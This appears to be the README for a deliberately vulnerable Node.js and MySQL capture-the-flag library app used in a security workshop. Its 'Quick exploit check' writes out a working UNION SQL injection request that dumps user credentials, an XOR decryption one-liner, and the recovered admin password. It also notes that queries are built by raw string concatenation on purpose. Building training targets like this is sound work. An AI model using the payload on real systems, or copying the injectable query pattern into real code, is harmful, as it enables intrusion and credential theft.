# BookNest 📚 — SQL Injection CTF target (Node.js + MySQL)

A small library-catalogue web app for the SHM Cyber Security workshop. It chains a
**UNION SQL injection** with a **reversible-cipher crack** and a **real admin login**
to reach one flag. Companion to the NovaKart (PHP) CTF — this one is a focused,
multi-step target built on a different stack so students see SQLi in Node.js.

> ⚠️ **Intentionally vulnerable. Authorized workshop use only.** Keep it gated and
> take it down afterwards. Do not deploy it as a real public site.

## The challenge (for players)
Three linked steps to the flag (`SHM{...}`):
1. **SQL injection** — a UNION injection on the public search page dumps the staff
   `users` table.
2. **Crypto** — the admin password is stored with a *reversible* cipher (not a hash).
   Decrypt it back to plaintext.
3. **Login** — sign in as admin with the recovered password; the dashboard reveals
   the flag.

There is **no login bypass and no flag in the database** — the only way in is to
actually recover the admin password.

*(Full walkthrough is in `SOLUTION.md` — keep that away from players.)*

## Stack
- Node.js + Express
- MySQL (via `mysql2`) — queries built by **raw string concatenation** on purpose
- `cookie-parser` for the staff session cookie
- No build step, three dependencies.

## Run locally
Requires Node ≥ 16 and a MySQL server.

```bash
# 1. create DB + user and import the seed (adjust client/port to your MySQL)
mysql -u root -e "CREATE DATABASE booknest CHARACTER SET utf8mb4;"
mysql -u root -e "CREATE USER 'booknest'@'localhost' IDENTIFIED BY 'booknestpass'; \
                  GRANT ALL ON booknest.* TO 'booknest'@'localhost';"
mysql -u booknest -pbooknestpass booknest < db/import.sql

# 2. install and start
npm install
npm start                      # http://localhost:3000
```
Defaults (host `127.0.0.1`, port `3306`, user `booknest`, pass `booknestpass`,
db `booknest`) are baked in. Override any with env vars (see `.env.example`).
On XAMPP (MySQL on **3307**): `DB_PORT=3307 npm start`.

### Quick exploit check
```bash
# 1. dump the users table via UNION
curl "localhost:3000/search?q=zzz%25%27%20UNION%20SELECT%20group_concat(username,0x3a,password),2,3%20FROM%20users--%20-"
# 2. decrypt the admin blob (base64 -> XOR key 'shm')
node -e 'const b=Buffer.from("P1kPAVwfCiNeCjdfQ1pb","base64"),k=Buffer.from("shm");console.log(Buffer.from(b.map((c,i)=>c^k[i%3])).toString())'
# 3. log in for real -> dashboard shows the flag
curl -i -X POST localhost:3000/login --data-urlencode "username=admin" --data-urlencode "password=L1br4ryK3y_2026"
```

## Deploy
See **`DEPLOY_HOSTINGER_NODE.md`** — Hostinger Node.js + MySQL steps, plus free
alternatives (Render/Railway/VPS) if your Hostinger plan is PHP-only.

## Layout
```
server.js                 the app (both vulnerable queries live here)
db/import.sql             schema + seed (CONTAINS THE FLAG)
public/css/style.css      styling
.env.example              env var template
DEPLOY_HOSTINGER_NODE.md  deployment guide
SOLUTION.md               instructor walkthrough — do not give to players
```
